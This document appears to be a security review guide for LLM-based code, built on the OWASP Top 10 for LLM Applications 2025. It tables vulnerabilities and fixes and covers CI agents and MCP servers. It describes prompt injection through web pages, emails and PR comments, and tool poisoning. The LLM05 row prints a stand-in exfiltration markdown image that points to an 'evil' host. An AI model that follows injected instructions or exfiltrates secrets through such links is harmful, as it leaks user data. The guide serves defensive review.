# LLM features and AI agents (OWASP Top 10 for LLM Applications 2025)

Apply when the code calls an LLM API, runs an agent with tools, builds RAG, or exposes MCP servers/tools.

## L1. Trust model

Model output is **untrusted input** — it is influenced by anything in the context window: user messages, retrieved
documents, web pages, emails, tool results, file contents, issue/PR text. Prompt injection cannot be fully filtered;
security comes from limiting what a compromised model can do.

## L2. Checks

| Check | Vulnerable when | Fix |
|---|---|---|
| **Improper output handling (LLM05)** | Model output reaches `eval`/`exec`, shell, SQL, file paths, `innerHTML`/markdown rendered as HTML, URLs fetched server-side, redirects. | Treat like user input at each sink (parameterize, escape, allowlist); render markdown with sanitization; strip/disable image auto-loading (data exfiltration via `![](https://evil/?q=secret)`). |
| **Excessive agency (LLM06)** | Agent tools can send email, move money, delete data, run shell, write repos, or read secrets, without per-action authorization or human confirmation; tools run with service credentials instead of the end user's. | Least-privilege tools scoped to the requesting user; human-in-the-loop for irreversible/high-impact actions; allowlisted commands/paths; separate read vs write tools. |
| **Prompt injection (LLM01)** | Untrusted content (web, docs, email, tickets, PR text) is concatenated into prompts of an agent that has tools or secrets. | Isolate untrusted content (clearly delimited, never as instructions), dual-LLM/quarantine patterns, restrict tools available when processing untrusted content, output validation. |
| **Sensitive info disclosure (LLM02)** | Secrets/PII in system prompts, RAG over documents the user may not read, conversation logs with PII, provider keys in clients (`dangerouslyAllowBrowser`). | Authz-filter retrieval by the requesting user; no secrets in prompts; redact logs; proxy all LLM calls server-side. |
| **System prompt leakage (LLM07)** | Security relies on the system prompt staying secret (embedded rules, credentials, internal URLs). | Assume the system prompt is public; enforce rules in code. |
| **Vector/embedding weaknesses (LLM08)** | Shared vector index across tenants; no metadata filter by tenant/user; user-uploaded docs poisoning shared retrieval. | Per-tenant namespaces/filters enforced server-side; provenance on chunks. |
| **Unbounded consumption (LLM10)** | Public endpoints proxying to paid models without auth, per-user quotas, max tokens, or timeouts. | Auth + per-user rate/cost limits + `max_tokens` + request size caps + budget alerts. |
| **Supply chain (LLM03) / poisoning (LLM04)** | Loading models with `pickle`-based formats (`torch.load` without `weights_only`), `trust_remote_code=True`, unpinned model revisions, fine-tuning on unvetted data. | safetensors, pinned revisions/hashes, no remote code, data provenance. |

## L3. Agents in developer tooling and CI

- AI agents triggered by issues/PR comments in CI (`issue_comment`, `pull_request_target`) with write tokens or
  secrets → anyone who can comment can inject instructions (critical when tools include shell/git push).
  Restrict triggers to trusted actors (`author_association`), drop write permissions, no secrets in that job.
- MCP servers: validate tool inputs (paths, URLs, commands) as untrusted; scope filesystem roots; authenticate remote
  MCP servers (OAuth), never pass tokens through to upstream APIs without audience checks; beware tool descriptions
  from third-party servers (tool poisoning).
